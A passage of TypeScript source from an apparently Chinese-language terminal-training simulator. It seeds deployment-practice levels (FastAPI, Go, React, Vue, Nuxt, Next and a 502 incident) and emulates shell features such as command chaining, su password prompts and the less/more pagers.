    "    REDIS_URL: str = \"redis://127.0.0.1:6379/0\"",
    "    LOG_LEVEL: str = \"info\"",
    "",
    "",
    "settings = Settings()",
    "",
  ]);
  seedDeployFile(state, `${base}/README.md`, [
    "# ops-chat",
    "",
    "FastAPI service (chat gateway). Runs with uvicorn:",
    "",
    "    python3 -m venv .venv",
    "    .venv/bin/pip install -r requirements.txt",
    "    .venv/bin/uvicorn app.main:app --host 0.0.0.0 --port 8000",
    "",
    "Runtime settings come from /etc/default/ops-chat (see app/config.py).",
    "",
  ]);
  // 依赖没装齐：只建了 venv，没装过 requirements（昨晚就是崩在这儿）
  seedDir(state.linuxFs!, `${base}/.venv/bin`);
  seedDir(state.linuxFs!, `${base}/.venv/lib/python3.11/site-packages`);
  seedDeployFile(state, `${base}/.venv/pyvenv.cfg`, ["home = /usr/bin", "include-system-site-packages = false", "version = 3.11.9"], 0o644, "deploy");
  seedDeployFile(state, `${base}/.venv/bin/activate`, ["# virtualenv activate (teaching stub)"], 0o644, "deploy");
  seedDeployFile(state, `${base}/.venv/bin/python`, ["\u007fELF"], 0o755, "deploy");
  seedDeployFile(state, `${base}/.venv/bin/pip`, [
    "#!/srv/ops-chat/.venv/bin/python",
    "# -*- coding: utf-8 -*-",
    "import re",
    "import sys",
    "from pip._internal.cli.main import main",
    "",
    "if __name__ == '__main__':",
    "    sys.argv[0] = re.sub(r'(-script\\.pyw?|\\.exe)?$', '', sys.argv[0])",
    "    sys.exit(main())",
  ], 0o755, "deploy");
  seedSymlinkDeploy(state, `${base}/.venv/bin/python3`, "python");
  seedSymlinkDeploy(state, `${base}/.venv/bin/pip3`, "pip");
  seedDeployFile(state, "/etc/default/ops-chat", [
    "# ops-chat runtime settings (read by systemd via EnvironmentFile=)",
    "PORT=8000",
    "REDIS_URL=redis://127.0.0.1:6379/0",
    "LOG_LEVEL=info",
    "",
  ], 0o644, "root");
  seedDeployUnit(state, "ops-chat", [
    "[Unit]",
    "Description=Ops Chat (FastAPI)",
    "After=network.target",
    "",
    "[Service]",
    "Type=simple",
    "User=deploy",
    `WorkingDirectory=${base}`,
    "EnvironmentFile=/etc/default/ops-chat",
    "ExecStart=/srv/ops-chat/.venv/bin/uvicorn app.main:app --host 0.0.0.0 --port 8000",
    "Restart=on-failure",
    "",
    "[Install]",
    "WantedBy=multi-user.target",
    "",
  ]);
  seedDeployApp(state, {
    unit: "ops-chat",
    dir: base,
    kind: "systemd",
    start: "uvicorn app.main:app --host 0.0.0.0 --port 8000",
    lang: "python",
    port: 8000,
    envFile: "/etc/default/ops-chat",
    env: ["DATABASE_URL"],
    health: "/healthz",
    healthBody: '{"status":"ok","db":"127.0.0.1:5432/ops_chat"}',
    routes: ["/api/chat"],
    logFile: "/var/log/apps/ops-chat.log",
    status: "Failed",
    loaded: false,
  });
  // 昨晚那一版留下的现场：systemd 起不来，日志留在机器上等人翻
  seedDeployFile(state, "/var/log/apps/ops-chat.log", [
    "Sep 11 23:41:07 ops-lab-web01 systemd[1]: Starting Ops Chat (FastAPI)...",
    "Sep 11 23:41:07 ops-lab-web01 systemd[1]: ops-chat.service: Failed at step EXEC spawning /srv/ops-chat/.venv/bin/uvicorn: No such file or directory",
    "Sep 11 23:41:07 ops-lab-web01 systemd[1]: ops-chat.service: Main process exited, code=exited, status=203/EXEC",
    "Sep 11 23:41:07 ops-lab-web01 systemd[1]: ops-chat.service: Failed with result 'exit-code'.",
    "",
  ]);
}

/** 软链接（种子用；makeSymlink 的签名太啰嗦，这里包一层） */
function seedSymlinkDeploy(state: ShellState, path: string, target: string) {
  makeSymlink(state.linuxFs!, path, target, "deploy", "deploy");
}

/** 关 4：Go 静态二进制（8080 上还躺着一个没人认领的老进程） */
function seedDeployGo(state: ShellState) {
  const base = "/srv/ops-metrics";
  seedDeployFile(state, `${base}/go.mod`, [
    "module ops-metrics",
    "",
    "go 1.22",
    "",
  ]);
  seedDeployFile(state, `${base}/cmd/api/main.go`, [
    "package main",
    "",
    "import (",
    '    "log"',
    '    "os"',
    "",
    '    "ops-metrics/internal/api"',
    ")",
    "",
    "func main() {",
    '    port := os.Getenv("PORT")',
    '    if port == "" {',
    '        port = "8080"',
    "    }",
    '    log.Printf("listening on :%s", port)',
    "    api.Serve(port)",
    "}",
    "",
  ]);
  seedDeployFile(state, `${base}/internal/api/router.go`, [
    "package api",
    "",
    "import (",
    '    "fmt"',
    '    "net/http"',
    ")",
    "",
    "func Serve(port string) {",
    '    http.HandleFunc("/healthz", func(w http.ResponseWriter, r *http.Request) {',
    '        fmt.Fprint(w, `{"status":"ok"}`)',
    "    })",
    '    http.HandleFunc("/metrics", func(w http.ResponseWriter, r *http.Request) {',
    '        fmt.Fprintf(w, "ops_http_requests_total 12843\\n")',
    "    })",
    '    http.ListenAndServe(":"+port, nil)',
    "}",
    "",
  ]);
  seedDeployFile(state, `${base}/README.md`, [
    "# ops-metrics",
    "",
    "Go metrics collector (single static binary).",
    "",
    "    go build -o bin/ops-metrics ./cmd/api",
    "    PORT=8080 ./bin/ops-metrics",
    "",
    "Port comes from the PORT environment variable (see the systemd unit).",
    "",
  ]);
  seedDeployApp(state, {
    unit: "ops-metrics",
    dir: base,
    kind: "systemd",
    start: "./bin/ops-metrics",
    lang: "go",
    health: "/healthz",
    healthBody: '{"status":"ok"}',
    routes: ["/metrics", "/healthz"],
    logFile: "/var/log/apps/ops-metrics.log",
    status: "Stopped",
    loaded: false,
  });
  // 老进程还占着 8080：它没有对应的单元（去年手工 nohup 起的），只能先 kill 掉
  state.listeners = [
    ...(state.listeners || []),
    { proto: "tcp", bind: "0.0.0.0", port: 8080, process: "ops-metrics", pid: 3311, fd: 6 },
  ];
}

/** 关 5：React SPA（dist 交给 nginx，深链接靠 try_files） */
function seedDeployReact(state: ShellState) {
  const base = "/srv/ops-console";
  seedDeployFile(state, `${base}/package.json`, [
    "{",
    '  "name": "ops-console",',
    '  "private": true,',
    '  "version": "1.0.0",',
    '  "type": "module",',
    '  "scripts": {',
    '    "dev": "vite",',
    '    "build": "vite build",',
    '    "preview": "vite preview"',
    "  },",
    '  "dependencies": {',
    '    "react": "^19.2.0",',
    '    "react-dom": "^19.2.0",',
    '    "react-router-dom": "^7.1.0"',
    "  },",
    '  "devDependencies": {',
    '    "vite": "^5.4.2",',
    '    "@vitejs/plugin-react": "^4.3.1"',
    "  }",
    "}",
    "",
  ]);
  seedDeployFile(state, `${base}/vite.config.js`, [
    'import { defineConfig } from "vite";',
    'import react from "@vitejs/plugin-react";',
    "",
    "export default defineConfig({",
    "  plugins: [react()],",
    "});",
    "",
  ]);
  seedDeployFile(state, `${base}/index.html`, [
    "<!DOCTYPE html>",
    '<html lang="en">',
    "  <head>",
    '    <meta charset="UTF-8" />',
    "    <title>Ops Console</title>",
    "  </head>",
    "  <body>",
    '    <div id="root"></div>',
    '    <script type="module" src="/src/main.jsx"></script>',
    "  </body>",
    "</html>",
    "",
  ]);
  seedDeployFile(state, `${base}/src/main.jsx`, [
    'import React from "react";',
    'import { createRoot } from "react-dom/client";',
    'import App from "./App.jsx";',
    "",
    'createRoot(document.getElementById("root")).render(<App />);',
    "",
  ]);
  seedDeployFile(state, `${base}/src/App.jsx`, [
    'import { BrowserRouter, Route, Routes } from "react-router-dom";',
    "",
    "export default function App() {",
    "  return (",
    "    <BrowserRouter>",
    "      <Routes>",
    '        <Route path="/" element={<h1>Ops Console</h1>} />',
    '        <Route path="/orders" element={<h1>Orders</h1>} />',
    "      </Routes>",
    "    </BrowserRouter>",
    "  );",
    "}",
    "",
  ]);
  seedDeployFile(state, `${base}/README.md`, [
    "# ops-console",
    "",
    "React SPA (Vite). Build once, then serve the static files with nginx.",
    "",
    "    npm ci",
    "    npm run build     # -> dist/",
    "",
    "It is a client side router: /orders does not exist on disk, the SPA renders it.",
    "",
  ]);
}

/** 关 6：Vue 子目录部署（/admin/ + alias 结尾那个斜杠） */
function seedDeployVue(state: ShellState) {
  const base = "/srv/ops-admin";
  seedDeployFile(state, `${base}/package.json`, [
    "{",
    '  "name": "ops-admin",',
    '  "private": true,',
    '  "version": "1.0.0",',
    '  "type": "module",',
    '  "scripts": {',
    '    "dev": "vite",',
    '    "build": "vite build"',
    "  },",
    '  "dependencies": {',
    '    "vue": "^3.5.13"',
    "  },",
    '  "devDependencies": {',
    '    "vite": "^5.4.2",',
    '    "@vitejs/plugin-vue": "^5.2.1"',
    "  }",
    "}",
    "",
  ]);
  seedDeployFile(state, `${base}/vite.config.js`, [
    'import { defineConfig } from "vite";',
    'import vue from "@vitejs/plugin-vue";',
    "",
    "// this dashboard is served under https://portal.ops-lab.local/admin/,",
    "// so every asset URL has to be prefixed with /admin/",
    "export default defineConfig({",
    "  plugins: [vue()],",
    '  base: "/admin/",',
    "});",
    "",
  ]);
  seedDeployFile(state, `${base}/index.html`, [
    "<!DOCTYPE html>",
    '<html lang="en">',
    "  <head>",
    '    <meta charset="UTF-8" />',
    "    <title>Ops Admin</title>",
    "  </head>",
    "  <body>",
    '    <div id="app"></div>',
    '    <script type="module" src="/src/main.js"></script>',
    "  </body>",
    "</html>",
    "",
  ]);
  seedDeployFile(state, `${base}/src/main.js`, [
    'import { createApp } from "vue";',
    'import App from "./App.vue";',
    "",
    "createApp(App).mount(\"#app\");",
    "",
  ]);
  seedDeployFile(state, `${base}/src/App.vue`, [
    "<template>",
    "  <main>",
    "    <h1>Ops Admin</h1>",
    '    <p>Served from a sub directory.</p>',
    "  </main>",
    "</template>",
    "",
  ]);
  seedDeployFile(state, `${base}/README.md`, [
    "# ops-admin",
    "",
    "Vue 3 admin console, published under the /admin/ path of the portal.",
    "",
    "    npm ci",
    "    npm run build     # dist/index.html references /admin/assets/... (see base in vite.config.js)",
    "",
    "nginx will be told to serve the dist directory as the /admin/ location.",
    "",
  ]);
}

/** 关 7：Nuxt SSR（node 起服务 + nginx 反代，静态资源交给 nginx 直发） */
function seedDeployNuxt(state: ShellState) {
  const base = "/srv/ops-blog";
  seedDeployFile(state, `${base}/package.json`, [
    "{",
    '  "name": "ops-blog",',
    '  "private": true,',
    '  "type": "module",',
    '  "scripts": {',
    '    "build": "nuxt build",',
    '    "dev": "nuxt dev",',
    '    "preview": "node .output/server/index.mjs"',
    "  },",
    '  "dependencies": {',
    '    "nuxt": "^3.13.0",',
    '    "vue": "^3.5.13"',
    "  }",
    "}",
    "",
  ]);
  seedDeployFile(state, `${base}/nuxt.config.ts`, [
    "export default defineNuxtConfig({",
    "  ssr: true,",
    '  nitro: { preset: "node-server" },',
    "});",
    "",
  ]);
  seedDeployFile(state, `${base}/app.vue`, [
    "<template>",
    '  <div class="page">',
    "    <NuxtPage />",
    "  </div>",
    "</template>",
    "",
  ]);
  seedDeployFile(state, `${base}/pages/index.vue`, [
    "<template>",
    "  <main>",
    "    <h1>Ops Blog</h1>",
    "  </main>",
    "</template>",
    "",
  ]);
  seedDeployFile(state, `${base}/README.md`, [
    "# ops-blog",
    "",
    "Nuxt 3 blog (server side rendering).",
    "",
    "    pnpm install",
    "    pnpm build        # -> .output/server/index.mjs + .output/public/",
    "",
    "Run it as a node service on port 3000 and put nginx in front of it:",
    "HTML comes from the node process, /_nuxt/ assets are static files.",
    "",
  ]);
  seedDeployApp(state, {
    unit: "ops-blog",
    dir: base,
    kind: "systemd",
    start: "node .output/server/index.mjs",
    lang: "node",
    framework: "nuxt",
    health: "/api/health",
    routes: ["/", "/blog"],
    logFile: "/var/log/apps/ops-blog.log",
    status: "Stopped",
    loaded: false,
  });
}

/** 关 8：Next standalone + PM2，再用 Docker 发一遍 */
function seedDeployNext(state: ShellState) {
  const base = "/srv/ops-web";
  seedDeployFile(state, `${base}/package.json`, [
    "{",
    '  "name": "ops-web",',
    '  "private": true,',
    '  "version": "1.0.0",',
    '  "scripts": {',
    '    "build": "next build",',
    '    "start": "next start"',
    "  },",
    '  "dependencies": {',
    '    "next": "16.3.4",',
    '    "react": "^19.2.0",',
    '    "react-dom": "^19.2.0"',
    "  }",
    "}",
    "",
  ]);
  seedDeployFile(state, `${base}/next.config.mjs`, [
    "/** @type {import('next').NextConfig} */",
    "const nextConfig = {",
    "  // standalone output keeps only what the server needs at runtime;",
    "  // on the release host we copy these directories and nothing else",
    '  output: "standalone",',
    "};",
    "",
    "export default nextConfig;",
    "",
  ]);
  seedDeployFile(state, `${base}/app/layout.jsx`, [
    "export const metadata = { title: \"Ops Web\" };",
    "",
    "export default function RootLayout({ children }) {",
    "  return (",
    '    <html lang="en">',
    "      <body>{children}</body>",
    "    </html>",
    "  );",
    "}",
    "",
  ]);
  seedDeployFile(state, `${base}/app/page.jsx`, [
    "export default function Page() {",
    "  return <h1>Ops Web</h1>;",
    "}",
    "",
  ]);
  seedDeployFile(state, `${base}/public/robots.txt`, [
    "User-agent: *",
    "Disallow: /internal",
    "",
  ]);
  seedDeployFile(state, `${base}/public/logo.svg`, [
    '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><circle cx="32" cy="32" r="30" fill="#16a34a"/></svg>',
    "",
  ]);
  seedDeployFile(state, `${base}/Dockerfile`, [
    "FROM node:22-alpine",
    "WORKDIR /app",
    "COPY .next/standalone ./",
    "COPY .next/static ./.next/static",
    "COPY public ./public",
    "ENV PORT=3000",
    "EXPOSE 3000",
    'CMD ["node", "server.js"]',
    "",
  ]);
  seedDeployFile(state, `${base}/.dockerignore`, [
    "node_modules",
    ".next/cache",
    "",
  ]);
  seedDeployFile(state, `${base}/README.md`, [
    "# ops-web",
    "",
    "Next.js app, deployed with output: \"standalone\" + PM2, and also shipped as a container.",
    "",
    "    npm ci",
    "    npm run build     # -> .next/standalone, .next/static, public",
    "",
    "    cp -r .next/static .next/standalone/.next/static   # skip this and the page loads blank",
    "    cp -r public .next/standalone/public",
    "    pm2 start .next/standalone/server.js --name ops-web",
    "    pm2 save",
    "",
    "    docker build -t ops-web:1.0 .",
    "    docker run -d -p 8080:3000 --name ops-web-docker ops-web:1.0",
    "",
  ]);
  seedDeployApp(state, {
    unit: "ops-web",
    dir: `${base}/.next/standalone`,
    kind: "pm2",
    start: "pm2 start .next/standalone/server.js --name ops-web",
    lang: "node",
    port: 3000,
    health: "/api/health",
    routes: ["/"],
    logFile: "/home/deploy/.pm2/logs/ops-web-out.log",
    status: "Stopped",
    loaded: true,
  });
}

/** 关 9：事故现场 —— 昨晚发完版，访问 / 一直 502（应用被改到 8081，nginx 还写着 8080） */
function seedDeployIncident(state: ShellState) {
  const base = "/srv/ops-api";
  seedSpringProject(state, base, { artifactId: "ops-api", name: "ops-api", port: 8081, cls: "OpsApiApplication" });
  // 产物昨晚就打好了：现场里它是「已经发布过一版」的服务
  seedDeployFile(state, `${base}/target/ops-api-1.0.0.jar`, ["\u007fELF (jar: spring boot fat jar, built 2026-09-11 22:58)"], 0o644, "deploy");
  seedDeployFile(state, `${base}/CHANGELOG.md`, [
    "# Changelog",
    "",
    "## 2026-09-11",
    "",
    "- moved the service to port 8081 for a staging rehearsal (TODO: roll back before release)",
    "- bumped spring-boot to 3.3.2",
    "",
  ]);
  seedNginxSite(state, "/etc/nginx/conf.d/ops-api.conf", [
    "server {",
    "    listen 80;",
    "    server_name api.ops-lab.local;",
    "",
    "    location / {",
    "        proxy_pass http://127.0.0.1:8080;",
    "    }",
    "}",
    "",
  ]);
  seedDeployUnit(state, "ops-api", [
    "[Unit]",
    "Description=Ops API (Spring Boot)",
    "After=network.target",
    "",
    "[Service]",
    "Type=simple",
    "User=deploy",
    `WorkingDirectory=${base}`,
    "ExecStart=/usr/bin/java -jar target/ops-api-1.0.0.jar",
    "Restart=on-failure",
    "",
    "[Install]",
    "WantedBy=multi-user.target",
    "",
  ]);
  seedDeployApp(state, {
    unit: "ops-api",
    dir: base,
    kind: "systemd",
    start: "java -jar target/ops-api-1.0.0.jar",
    lang: "java",
    configFile: "src/main/resources/application.yml",
    health: "/actuator/health",
    healthBody: '{"status":"UP"}',
    routes: ["/", "/api/orders"],
    logFile: "/var/log/apps/ops-api.log",
    status: "Stopped",
    loaded: true,
  });
  // 昨晚就是这么起来的：端口、监听、启动日志都按真实链路走一遍（不手写假日志）。
  // 注意这里**不建**开机自启的软链：老值班只 systemctl start 过，没 enable ——
  // 「重启机器服务没起来」是这类事故的标准后续，学生这一关要顺手补上
  const app = findDeployApp(state, "ops-api");
  if (app) deployStartApp(state, app, null);
  // nginx 也在跑，配置是最新一次的（指向 8080 —— 就是它和 8081 对不上，才 502）
  const parse = parseNginxFiles(state);
  state.deploySites = deploySiteTable(parse);
  deployNginxStart(state);
}

const DEPLOY_LEVEL_SEEDS: Record<number, LevelSeed> = {
  1: seedDeploySpringBoot,
  2: seedDeployCloud,
  3: seedDeployFastapi,
  4: seedDeployGo,
  5: seedDeployReact,
  6: seedDeployVue,
  7: seedDeployNuxt,
  8: seedDeployNext,
  9: seedDeployIncident,
};

/**
 * 按关卡把「开场世界」种进初始状态（沙盒和非剧情关卡原样返回）。
 * 初始化和「还原环境」都要走这里，否则重开一局会掉回公共教学机、剧情对不上。
 *
 * 每个平台一张表：Linux 的公共教学机是干净的，剧情关全靠种子；部署实战机也一样 ——
 * 「这一关要发布的那个项目」只在进入那一关时才落到 /srv 里。
 */
const LEVEL_SEEDS: Record<PlatformId, Record<number, LevelSeed>> = {
  linux: LINUX_LEVEL_SEEDS,
  git: {},
  windows: {},
  docker: {},
  deploy: DEPLOY_LEVEL_SEEDS,
};

export function seedQuestState(state: ShellState, platform: PlatformId, levelId?: number): ShellState {
  if (!levelId) return state;
  LEVEL_SEEDS[platform]?.[levelId]?.(state);
  return state;
}

// ─── Command Router ──────────────────────────────────────────

export function executeCommand(platform: PlatformId, raw: string, previous: ShellState): CommandResult {
  const state: ShellState = structuredClone(previous);
  const command = raw.trim();
  if (!command) return result(state, [], "等待下一条命令", "terminal", "empty");
  if (platform === "linux" && command.includes("&&")) return executeLinuxChain(command, state);
  if (platform === "linux") return executeLinux(command, state);
  if (platform === "git") return executeGit(command, state);
  if (platform === "windows") return executeWindows(command, state);
  if (platform === "deploy") return executeDeploy(command, state);
  return executeDocker(command, state);
}

/** 支持 `a && b`：前一条没报错才继续下一条（和真机的短路行为一致） */
function executeLinuxChain(raw: string, state: ShellState): CommandResult {
  const parts = raw.split("&&").map((s) => s.trim()).filter(Boolean);
  const lines: ShellLine[] = [];
  let effect = "按顺序执行了多条命令";
  let focus = "terminal";
  let action = "chain";
  for (const part of parts) {
    const one = executeLinux(part, state);
    lines.push(...one.lines);
    effect = one.effect;
    focus = one.focus;
    action = one.action;
    const failed = one.lines.some((l) => l.tone === "error");
    state.exitCode = failed ? 1 : 0;
    if (failed) break; // && 短路：前面失败了，后面不再执行
  }
  return result(state, lines, effect, focus, action);
}

/** su 输入密码后由界面调用：校验 + 执行挂起的动作 */
export function submitPassword(previous: ShellState, password: string): CommandResult {
  const state: ShellState = structuredClone(previous);
  const pending = state.pendingAuth;
  state.pendingAuth = null;
  if (!pending) return result(state, [err("su: no password prompt is pending")], "没有挂起的认证请求", "terminal", "error");

  const targetUser = pending.target;
  const target = state.users?.[targetUser];
  if (!target) return result(state, [err(`su: user ${targetUser} does not exist`)], "用户不存在", "identity", "error");

  if (password !== (target.password || TEACHING_PASSWORD)) {
    // 和真机一样给三次机会：密码错了不退出，可以接着输；终端只回 su 自己的那句话
    const tries = (pending.tries || 0) + 1;
    if (tries < 3) {
      state.pendingAuth = { ...pending, tries };
      return result(
        state,
        [err("su: Authentication failure")],
        `密码错误，可以再试一次（第 ${tries}/3 次；教学密码 ${TEACHING_PASSWORD}）`,
        "identity",
        "auth-failed",
      );
    }
    return result(
      state,
      [err("su: Authentication failure")],
      `连续 3 次密码错误，su 已取消（教学密码 ${TEACHING_PASSWORD}）`,
      "identity",
      "auth-failed",
    );
  }

  const prevUser = state.currentUser || "student";
  state.suStack = [...(state.suStack || []), prevUser];
  state.originalUser = prevUser;
  state.currentUser = targetUser;
  syncUserEnv(state, pending.login);
  if (!pending.login) state.cwd = state.cwd || target.home;
  const loginTail = pending.login
    ? `登录式切换（su -）：HOME=${target.home}，工作目录一起切过去，环境变量重新加载。`
    : `普通切换（su）：只换身份，目录还在 ${state.cwd}，$HOME 也没变 —— 真机就是这样，想连环境一起换要用 su - ${targetUser}。`;
  return result(
    state,
    [],
    `切换到 ${targetUser}：${loginTail}`,
    "identity",
    "su",
  );
}

// ─── Linux 分页器：less / more ────────────────────────────────

/** 一屏多少行正文（真机是「终端高 - 1 行状态行」，这里取 20 行） */
const PAGER_SCREEN = 20;
/** 模拟 gzip：-z 之后归档体积按这个比例缩水（日志类文本在真机上就是这个量级） */
const TAR_GZIP_RATIO = 0.33;

/** 文件内容按行拆开 —— 末尾那个换行不代表多出一个空行（真机的 head/tail/wc 都不数它） */
function fileLines(content: string): string[] {
  if (!content) return [];
  const lines = content.split("\n");
  if (lines[lines.length - 1] === "") lines.pop();
  return lines;
}

/**
 * 分页器当前这一屏：正文 + 底部状态行。
 * 终端是追加式的、没有光标定位，所以一屏就是「正文 + 状态行」，状态行顺带充当两屏之间
 * 的分隔 —— 和 `script` 录下来的真机会话长得一样。less 的状态行是 ":"，more 是
 * "--More--(46%)"，看到文件尾都是 "(END)"。文件比一屏还短时第一次就打出 (END)。
 */
function pagerScreen(state: ShellState): ShellLine[] {
  const session = state.pagerSession;
  if (!session) return [];
  const total = session.lines.length;
  const maxTop = Math.max(0, total - PAGER_SCREEN);
  session.top = Math.max(0, Math.min(session.top, maxTop));
  const body = session.lines.slice(session.top, session.top + PAGER_SCREEN);
  const rows: ShellLine[] = body.map((text) => ({ text }));
  if (session.top + body.length >= total) return [...rows, info("(END)")];
  const percent = total ? Math.round(((session.top + body.length) / total) * 100) : 100;
  return [...rows, info(session.cmd === "more" ? `--More--(${percent}%)` : ":")];
}

/** h / ?：真机 less/more 都自带帮助页，学生卡住了按 h 自己就能走出来 */
function pagerHelp(cmd: "less" | "more"): ShellLine[] {
  const lines = cmd === "more"
    ? [
        "",
        "q            quit",
        "SPACE, z     next page",
        "RETURN, j    next line",
        "d            half a page down",
        "b            back one page (files only)",
        "=            show the current line number",
        "/pattern     search forward",
        "n            next match",
        "h            this help",
        "",
        "more has no k, g or G -- that is why everyone uses less.",
      ]
    : [
        "",
        "q            quit",
        "SPACE, f, z  next page",
        "b            back one page",
        "j            next line",
        "k            previous line",
        "d / u        half a page down / up",
        "g            go to the first line",
        "G            go to the last line",
        "/pattern     search forward",
        "n / N        next / previous match",
        "h            this help",
      ];
  return [{ text: `Recognized commands (${cmd}):`, tone: "info" }, ...lines.map((text) => ({ text }))];
}

/** n / N：在当前这次搜索的命中里前后跳 */
function pagerJump(state: ShellState, direction: 1 | -1): CommandResult {
  const session = state.pagerSession!;
  const log = state.pagerLog!;
  if (!session.query) return result(state, [], "还没搜索过（先按 / 再输入要找的词）", "file", "pager");
  const next = session.hitIndex + direction;
  if (next < 0 || next >= session.hits.length) {
    // 真机 less/more 到头了就回这一句，画面不动
    return result(state, [warn(`Pattern not found: ${session.query}`)], `没有更多 "${session.query}" 的命中了`, "file", "pager");
  }
  session.hitIndex = next;
  session.top = session.hits[next];
  log.nextMatch = (log.nextMatch || 0) + 1;
  return result(state, pagerScreen(state), `跳到第 ${next + 1}/${session.hits.length} 处 "${session.query}"`, "file", "pager");
}

/**
 * 分页器里的一个原始按键（界面在 view 态把每个键都送进来）。
 * 不认识、或者这个分页器没有的键，真机就是响一声铃、屏幕不动 —— 这里也不打印任何东西。
 */
export function pagerKey(previous: ShellState, key: string): CommandResult {
  const state: ShellState = structuredClone(previous);
  const session = state.pagerSession;
  const log = state.pagerLog;
  if (!session || !log) return result(state, [], "分页器没打开", "terminal", "pager-none");
  const isMore = session.cmd === "more";
  const maxTop = () => Math.max(0, session.lines.length - PAGER_SCREEN);
  const draw = (effect: string) => result(state, pagerScreen(state), effect, "file", "pager");
  /** more 没有的键：真机不认，画面一点不动 —— 但账本记下来（「按了没反应」本身也是考点） */
  const ignored = (effect: string) => {
    log.ignored = [...(log.ignored || []), key];
    return result(state, [], effect, "file", "pager");
  };

  switch (key) {
    case " ":
    case "f":
    case "z":
    case "PageDown":
      session.top = Math.min(maxTop(), session.top + PAGER_SCREEN);
      log.pagedDown = (log.pagedDown || 0) + 1;
      return draw(`往下翻了一屏（第 ${session.top + 1} 行起）`);
    case "b":
    case "PageUp":
      session.top = Math.max(0, session.top - PAGER_SCREEN);
      log.pagedUp = (log.pagedUp || 0) + 1;
      return draw(`往回翻了一屏（第 ${session.top + 1} 行起）`);
    case "d":
      session.top = Math.min(maxTop(), session.top + Math.floor(PAGER_SCREEN / 2));
      return draw("往下翻了半屏");
    case "u":
      if (isMore) return ignored("more 里没有 u");
      session.top = Math.max(0, session.top - Math.floor(PAGER_SCREEN / 2));
      return draw("往回翻了半屏");
    case "j":
    case "Enter":
    case "ArrowDown":
    case "e":
      session.top = Math.min(maxTop(), session.top + 1);
      return draw("往下走一行");
    case "k":
    case "ArrowUp":
    case "y":
      if (isMore) return ignored("more 里没有 k（这就是大家都用 less 的原因）");
      session.top = Math.max(0, session.top - 1);
      return draw("往回走一行");
    case "g":
    case "Home":
      if (isMore) return ignored("more 里没有 g");
      session.top = 0;
      log.jumpedTop = true;
      return draw("g：跳回文件开头");
    case "G":
    case "End":
      if (isMore) return ignored("more 里没有 G");
      session.top = maxTop();
      log.jumpedEnd = true;
      return draw("G：跳到文件末尾");
    case "/":
      return result(state, [], "输入要找的内容，回车开始搜索（Esc 取消）", "file", "pager-search");
    case "n":
      return pagerJump(state, 1);
    case "N":
      if (isMore) return ignored("more 里没有 N");
      return pagerJump(state, -1);
    case "=":
      if (!isMore) return ignored("less 里没有 =（要看行号按 :f 或用 -N 打开）");
      return result(state, [info(String(session.top + 1))], "看了当前行号（more 的 = 键）", "file", "pager");
    case "h":
    case "?":
      return result(state, pagerHelp(session.cmd), `看了 ${session.cmd} 的帮助页`, "file", "pager-help");
    case "q":
    case "Q":
    case "ctrl+c":
      // more 的 INTERRUPT 就是退出；less 里 Ctrl+C 不退出（真机行为），要按 q
      if (key === "ctrl+c" && !isMore) return ignored("less 里 Ctrl+C 不退出 —— 按 q");
      log.exited = true;
      state.pagerSession = undefined;
      return result(state, [], `${session.cmd}: 按 q 退出，回到 shell`, "file", "pager-quit");
    default:
      return ignored(`${session.cmd} 不认识这个键`);
  }
}

/** / 之后那串搜索词：界面在搜索态收到回车后调用 */
export function pagerSearch(previous: ShellState, pattern: string): CommandResult {
  const state: ShellState = structuredClone(previous);
  const session = state.pagerSession;
  const log = state.pagerLog;
  if (!session || !log) return result(state, [], "分页器没打开", "terminal", "pager-none");
  // 空模式 = 重复上一次搜索（真机 less 就是这么设计的）
  const needle = pattern.trim() || session.query || "";
  if (!needle) return result(state, pagerScreen(state), "没给搜索词", "file", "pager");
  // 真机 less 的搜索默认区分大小写
  const re = new RegExp(needle.replace(/[.*+?^${}()|[\]\\]/g, "\\$&"));
  const hits = session.lines
    .map((line, index) => ({ line, index }))
    .filter((item) => re.test(item.line))
    .map((item) => item.index);
  session.query = needle;
  session.hits = hits;
  session.hitIndex = 0;
  log.searched = [...(log.searched || []), needle];
  if (!hits.length) {
    // 真机也是一句 Pattern not found，画面不动
    return result(state, [warn(`Pattern not found: ${needle}`)], `在 ${session.path} 里没找到 "${needle}"`, "file", "pager");
  }
  session.top = hits[0];
  return result(state, pagerScreen(state), `搜索 "${needle}"：命中 ${hits.length} 处，n 看下一处`, "file", "pager");
}

// ─── Linux Executor (Tree-based Filesystem) ──────────────────

function getLinuxUser(state: ShellState): LinuxUser {
  return state.users?.[state.currentUser || "student"] || DEFAULT_USERS.student;
}

/* ── 通配符 ──────────────────────────────────────────────────
   真机是 bash 在把命令交给程序之前就把 * ? 展开了，程序根本看不到星号。
   所以这里也在派发之前先把参数展开好（引号里的模式串不展开）。 */

/** ls -l 的单行长格式，单个文件和多个文件共用一套；-h 时体积换成 K/M/G */
function lsLongLine(node: FsNode, human = false): string {
  // 目录的权限位首字符是 d（真机 ls -l 就是这么打的）
  const prefix = node.type === "dir" ? "d" : node.type === "symlink" ? "l" : "-";
  const arrow = node.type === "symlink" && node.target ? ` -> ${node.target}` : "";
  // 真机 ls -l 打的是字节数，-h 才换成人看的单位：2097152 是 2.0M，同一份文件两种面孔
  const size = formatSize(node.size, human);
  return `${prefix}${modeToString(node.mode)}  ${node.owner.padEnd(8)} ${node.group.padEnd(8)} ${size.padStart(6)} ${formatLsDate(node.modified)} ${node.name}${arrow}`;
}

function globToRegExp(pattern: string): RegExp {
  const escaped = pattern
    .replace(/[.+^${}()|[\]\\]/g, "\\$&")
    .replace(/\*/g, "[^/]*")
    .replace(/\?/g, "[^/]");
  return new RegExp(`^${escaped}$`);
}

/** 把一个模式串（如 /tmp/*.tar.gz）展开成它命中的路径列表，按字母序 */
function globMatch(root: FsNode, cwd: string, pattern: string, home: string): string[] {
  const cut = pattern.lastIndexOf("/");
  const dirPart = cut < 0 ? "." : pattern.slice(0, cut) || "/";
  const namePart = pattern.slice(cut + 1);
  const dir = getNode(root, resolvePath(cwd, dirPart, home));
  if (!dir || dir.type !== "dir" || !dir.children) return [];
  const re = globToRegExp(namePart);
  return Array.from(dir.children.keys())
    // 真机 glob 不会命中隐藏文件，除非模式串自己以点开头（ls .*）
    .filter((name) => (namePart.startsWith(".") || !name.startsWith(".")) && re.test(name))
    .sort((a, b) => a.localeCompare(b))
    .map((name) => (dirPart === "." ? name : `${dirPart}/${name}`));
}

/** 展开整条命令里的通配符；一个都没命中时原样保留（真机也这样，由命令自己报错） */
function expandGlobs(command: string, root: FsNode, cwd: string, home: string): string {
  return command
    .split(/\s+/)
    .map((token) => {
      if (/^['"]/.test(token) || !/[*?]/.test(token)) return token;
